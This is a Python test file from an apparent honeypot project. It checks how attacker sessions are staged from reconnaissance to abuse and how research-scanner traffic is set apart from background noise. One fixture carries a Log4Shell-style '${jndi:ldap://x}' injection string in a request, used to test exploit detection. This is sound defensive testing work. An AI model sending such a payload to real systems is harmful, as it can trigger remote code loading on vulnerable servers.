# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 Victor Guedes De Lima and the Decoy contributors
"""Intent stage (recon -> access -> abuse), use signals and background noise."""

import pytest

from decoy.db.enums import Classification, EventAction, IntentStage, Protocol, UseSignal
from decoy.engine import fixtures
from decoy.engine.analysis import analyze_session
from decoy.engine.enrich import classify_user_agent
from decoy.engine.types import UserAgentFamily

MATERIAL = fixtures.synthetic_material()
DECOYS = fixtures.demo_decoy_infos(MATERIAL)
CENSYS_UA = "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)"


def _seed(key: str) -> fixtures.DemoScenario:
    return next(s for s in fixtures.demo_scenarios() if s.key == key)


def _research_scan(*extra: fixtures.SeedEvent) -> list[fixtures.SeedEvent]:
    events = [
        fixtures.SeedEvent(
            offset_s=i * 0.4,
            protocol=Protocol.HTTP,
            action=EventAction.HTTP_REQUEST,
            src_ip="203.0.113.9",
            decoy_key="admin_app",
            user_agent=CENSYS_UA,
            http=fixtures._http("GET", "admin.tessivabank.com.br", path),
            status=404 if path != "/" else 200,
        )
        for i, path in enumerate(["/", "/favicon.ico", "/robots.txt", "/.well-known/security.txt"])
    ]
    return events + list(extra)


def _analyze(events: list[fixtures.SeedEvent]):
    scenario = fixtures.DemoScenario("t", "t", Classification.UNKNOWN, events)
    return analyze_session(fixtures.scenario_events(scenario, MATERIAL), DECOYS)


@pytest.mark.parametrize(
    ("key", "stage", "signals"),
    [
        ("human_operator", IntentStage.ABUSE, [UseSignal.DECOY_CREDENTIAL]),
        ("scripted_scanner", IntentStage.RECON, []),
        ("ai_agent", IntentStage.ABUSE, [UseSignal.DECOY_CREDENTIAL, UseSignal.BAIT_TOOL]),
    ],
)
def test_seed_session_intent(key: str, stage: IntentStage, signals: list[UseSignal]) -> None:
    intent = analyze_session(fixtures.scenario_events(_seed(key), MATERIAL), DECOYS).intent
    assert intent.stage == stage
    assert intent.use_signals == signals
    assert intent.reasons


def test_research_scanner_recon_is_background_noise() -> None:
    analysis = _analyze(_research_scan())
    assert analysis.intent.stage == IntentStage.RECON
    assert analysis.scoring.classification == Classification.BACKGROUND_NOISE


def test_research_scanner_sending_an_exploit_is_not_noise() -> None:
    exploit = fixtures.SeedEvent(
        offset_s=3.0,
        protocol=Protocol.HTTP,
        action=EventAction.HTTP_REQUEST,
        src_ip="203.0.113.9",
        decoy_key="admin_app",
        user_agent=CENSYS_UA,
        http=fixtures._http("GET", "admin.tessivabank.com.br", "/", "q=${jndi:ldap://x}"),
        status=400,
    )
    analysis = _analyze(_research_scan(exploit))
    assert analysis.intent.stage == IntentStage.ABUSE
    assert analysis.intent.use_signals == [UseSignal.EXPLOIT_PAYLOAD]
    assert analysis.scoring.classification != Classification.BACKGROUND_NOISE


def test_research_scanner_mixed_with_other_clients_is_not_noise() -> None:
    other = fixtures.SeedEvent(
        offset_s=2.0,
        protocol=Protocol.HTTP,
        action=EventAction.HTTP_REQUEST,
        src_ip="203.0.113.9",
        decoy_key="admin_app",
        user_agent="curl/8.5.0",
        http=fixtures._http("GET", "admin.tessivabank.com.br", "/admin"),
        status=404,
    )
    analysis = _analyze(_research_scan(other))
    assert analysis.scoring.classification != Classification.BACKGROUND_NOISE


@pytest.mark.parametrize(
    ("ua", "family"),
    [
        (CENSYS_UA, UserAgentFamily.RESEARCH_SCANNER),
        (
            "Expanse, a Palo Alto Networks company, searches across the global IPv4",
            UserAgentFamily.RESEARCH_SCANNER,
        ),
        (fixtures.SCANNER_UA, UserAgentFamily.SCANNER),
        (fixtures.FIREFOX_UA, UserAgentFamily.BROWSER),
    ],
)
def test_user_agent_families(ua: str, family: UserAgentFamily) -> None:
    assert classify_user_agent(ua)[0] == family
